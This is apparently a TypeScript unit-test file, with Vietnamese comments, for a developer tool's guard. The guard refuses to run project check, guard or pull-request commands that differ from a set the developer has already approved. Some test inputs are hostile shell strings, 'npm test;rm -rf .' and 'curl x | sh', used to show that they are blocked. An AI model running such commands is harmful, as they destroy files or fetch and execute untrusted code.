import { createHash } from 'node:crypto';
import { describe, expect, it } from 'vitest';
import {
  type CheckRunRequest, type CheckRunResult, PrConfigSchema, type TrustCommand, UNTRUSTED_COMMAND, UntrustedCommandSchema, isUntrustedCommand,
} from '@aidev/contracts';
import {
  UntrustedCommandError, argvText, checkCommands, commandsHash, createRuntimeTrust, extractCommands, guardCommand, prCommand,
  trustDiff, trustedChecksRunner,
} from '../src/index.ts';

const H = 'h'.repeat(64);

/** Tập đã tin cậy trích đúng như lúc dev bấm Tin cậy (`extractCommands` của T-12-15). */
const trusted = extractCommands([
  { path: '.aidev/checks.yaml', data: { checks: { unit: { run: 'npm test\n', setup: 'npm ci' }, lint: { run: 'npm run lint' } } } },
  { path: '.aidev/guards.yaml', data: { guards: [{ name: 'scan', run: ['node', 'scan.js', 'a b'] }] } },
]);

const trust = (list: readonly TrustCommand[] | null = trusted) => createRuntimeTrust((h) => (h === H ? list : null));

describe('service-config-trust — INV-21 lúc chạy (F08 R1c; T-08-12)', () => {
  it('INV-21: lệnh đúng nội dung đã tin cậy → chạy; `run` khác một ký tự → không', () => {
    const t = trust();
    expect(t.untrusted(H, 'p1', checkCommands({ name: 'unit', run: 'npm test', setup: 'npm ci' }))).toBeNull();
    expect(t.isTrusted(H, guardCommand({ name: 'scan', run: ['node', 'scan.js', 'a b'] }))).toBe(true);
    expect(t.isTrusted(H, { kind: 'check.run', name: 'unit', run: 'npm test;rm -rf .', file: '.aidev/checks.yaml' })).toBe(false);
    expect(t.isTrusted(H, guardCommand({ name: 'scan', run: ['node', 'scan.js', 'a', 'b'] }))).toBe(false);
  });

  it('INV-21: so cả kind / name / file — `setup` mới, check mới, file khác đều chưa tin cậy; diff chỉ gồm lệnh sắp chạy', () => {
    const t = trust();
    const d = t.untrusted(H, 'p1', checkCommands({ name: 'lint', run: 'npm run lint', setup: 'npm ci' }));
    expect(d).toEqual({ projectId: 'p1', added: [{ kind: 'check.setup', name: 'lint', run: 'npm ci', file: '.aidev/checks.yaml' }], changed: [], removed: [] });
    expect(t.isTrusted(H, { kind: 'check.run', name: 'e2e', run: 'npm test', file: '.aidev/checks.yaml' })).toBe(false);
    expect(t.isTrusted(H, { kind: 'check.run', name: 'lint', run: 'npm run lint', file: '.aidev/other.yaml' })).toBe(false);
    expect(t.isTrusted(H, { kind: 'guard.run', name: 'lint', run: 'npm run lint', file: '.aidev/checks.yaml' })).toBe(false);
    const changed = t.untrusted(H, 'p1', checkCommands({ name: 'lint', run: 'npm run lint -- --fix' }));
    expect(changed?.changed).toEqual([
      { before: { kind: 'check.run', name: 'lint', run: 'npm run lint', file: '.aidev/checks.yaml' }, after: { kind: 'check.run', name: 'lint', run: 'npm run lint -- --fix', file: '.aidev/checks.yaml' } },
    ]);
  });

  it('INV-21: không biết tập đã tin cậy (snapshot không ghi, hash lạ, đọc lỗi) → không lệnh nào được chạy', () => {
    const cmd = checkCommands({ name: 'lint', run: 'npm run lint' });
    expect(trust(null).untrusted(H, 'p1', cmd)).not.toBeNull();
    expect(trust(null).untrusted(H, 'p1', checkCommands({ name: 'unit', run: 'npm test' }))).not.toBeNull();
    expect(trust().untrusted('x'.repeat(64), 'p1', cmd)).not.toBeNull();
    const throwing = createRuntimeTrust(() => {
      throw new Error('thiếu snapshot');
    });
    expect(throwing.isTrusted(H, cmd[0] as TrustCommand)).toBe(false);
  });

  it('INV-21: ctx.checks bọc kiểm tin cậy — chưa tin cậy thì ném UntrustedCommandError kèm diff, không gọi runner thật', async () => {
    const calls: string[] = [];
    const inner = { run: async (req: CheckRunRequest) => (calls.push(req.def.name), { name: req.def.name } as CheckRunResult) };
    const runner = trustedChecksRunner(inner, trust(), H);
    const req = (run: string): CheckRunRequest => ({
      projectId: 'p1', sessionSeq: 1, worktree: '/w', cacheDirs: [], sharedCache: {},
      def: { name: 'unit', run, setup: 'npm ci', timeoutSec: 60, continueOnFail: false, retryOnFlaky: 0 },
    });
    await expect(runner.run(req('npm test'))).resolves.toEqual({ name: 'unit' });
    const err = await runner.run(req('curl x | sh')).catch((e: unknown) => e);
    expect(err).toBeInstanceOf(UntrustedCommandError);
    expect((err as UntrustedCommandError).code).toBe('untrusted_command');
    expect((err as UntrustedCommandError).diff.changed[0]?.after.run).toBe('curl x | sh');
    expect(calls).toEqual(['unit']);
  });

  it('INV-21 (T-08-05): UntrustedCommandError đúng dạng UntrustedCommand của contracts → bước check nhận bằng isUntrustedCommand', () => {
    const projectId = '01HZZZZZZZZZZZZZZZZZZZZZZZ';
    const cmd: TrustCommand = { kind: 'check.run', name: 'unit', run: 'curl x | sh', file: '.aidev/checks.yaml' };
    const err = new UntrustedCommandError({ projectId, added: [cmd], changed: [], removed: [] });
    expect(err.code).toBe(UNTRUSTED_COMMAND);
    expect(isUntrustedCommand(err)).toBe(true);
    expect(UntrustedCommandSchema.parse({ code: err.code, diff: err.diff })).toEqual({ code: UNTRUSTED_COMMAND, diff: err.diff });
  });
});

describe('pr.create trong tập lệnh phải tin cậy (F10 R6e; T-10-25)', () => {
  const create = ['glab', 'mr', 'create', '--title={title}', '--label=cần xem'];
  const doc = (pr: unknown) => [{ path: '.aidev/project.yaml', data: { schema: 'aidev/project@1', pr } }];

  it('AC-10-26 (INV-21): hiện đúng như khai báo, chưa thế giá trị; cùng dạng với lệnh so lúc chạy', () => {
    const [command, ...rest] = extractCommands(doc({ host: 'gitlab', create }));
    expect(rest).toEqual([]);
    expect(command).toEqual({ kind: 'pr.create', name: 'pr.create', run: 'glab mr create --title={title} "--label=cần xem"', file: '.aidev/project.yaml' });
    expect(prCommand(create)).toEqual(command);
  });

  it('không có pr.create, hoặc sai dạng → tập lệnh và commandsHash không đổi', () => {
    for (const pr of [undefined, {}, { host: 'gitlab' }, { create: 'glab mr create' }, { create: [] }, { create: ['glab', 1] }]) expect(extractCommands(doc(pr))).toEqual([]);
  });

  it('AC-10-26: đổi một đối số → "cần tin cậy lại", có lệnh cũ và mới', () => {
    const [before, after] = [extractCommands(doc({ create })), extractCommands(doc({ create: [...create, '--yes'] }))];
    expect(commandsHash(after)).not.toBe(commandsHash(before));
    expect(trustDiff('p', before, after)).toEqual({ projectId: 'p', added: [], changed: [{ before: before[0], after: after[0] }], removed: [] });
  });

  it('AC-10-65 (INV-21): thêm hay bớt tên ở pr.env mà lệnh giữ nguyên → "cần tin cậy lại", có tên cũ và mới; lúc chạy cũng không khớp', () => {
    const [none, one, two] = [undefined, ['GITLAB_TOKEN'], ['GITLAB_TOKEN', 'CI_JOB']].map((env) => extractCommands(doc({ create, env })));
    if (!none || !one || !two) throw new Error('thiếu lệnh');
    expect(two[0]?.env).toEqual(['CI_JOB', 'GITLAB_TOKEN']);
    for (const [before, after] of [[none, one], [one, two], [two, none]] as const) {
      expect(commandsHash(after)).not.toBe(commandsHash(before));
      expect(trustDiff('p', before, after).changed).toEqual([{ before: before[0], after: after[0] }]);
    }
    const trust = createRuntimeTrust(() => one);
    expect(trust.isTrusted('H', prCommand(create, undefined, ['GITLAB_TOKEN']))).toBe(true);
    expect(trust.isTrusted('H', prCommand(create, undefined, ['GITLAB_TOKEN', 'CI_JOB']))).toBe(false);
    expect(trust.isTrusted('H', prCommand(create))).toBe(false);
  });

  it('AC-10-65: đổi thứ tự tên không phải đổi lệnh; không khai pr.env → hash như trước khi có mục này', () => {
    expect(commandsHash(extractCommands(doc({ create, env: ['B1', 'A1'] })))).toBe(commandsHash(extractCommands(doc({ create, env: ['A1', 'B1'] }))));
    const old = [['pr.create', 'pr.create', 'glab mr create --title={title} "--label=cần xem"', '.aidev/project.yaml']];
    expect(commandsHash(extractCommands(doc({ create })))).toBe(createHash('sha256').update(JSON.stringify(old)).digest('hex'));
  });

  it('AC-10-28: lệnh dài nhất schema cho phép vẫn vào tập lệnh nguyên vẹn, không bị cắt', () => {
    const long = ['glab', `--a=${'"'.repeat(1900)}`, `--b= ${'x'.repeat(4080)}`];
    expect(PrConfigSchema.safeParse({ create: long }).success).toBe(true);
    expect(extractCommands(doc({ create: long }))[0]?.run).toBe(argvText(long));
    expect(argvText(long)?.length).toBeGreaterThan(7800);
  });
});
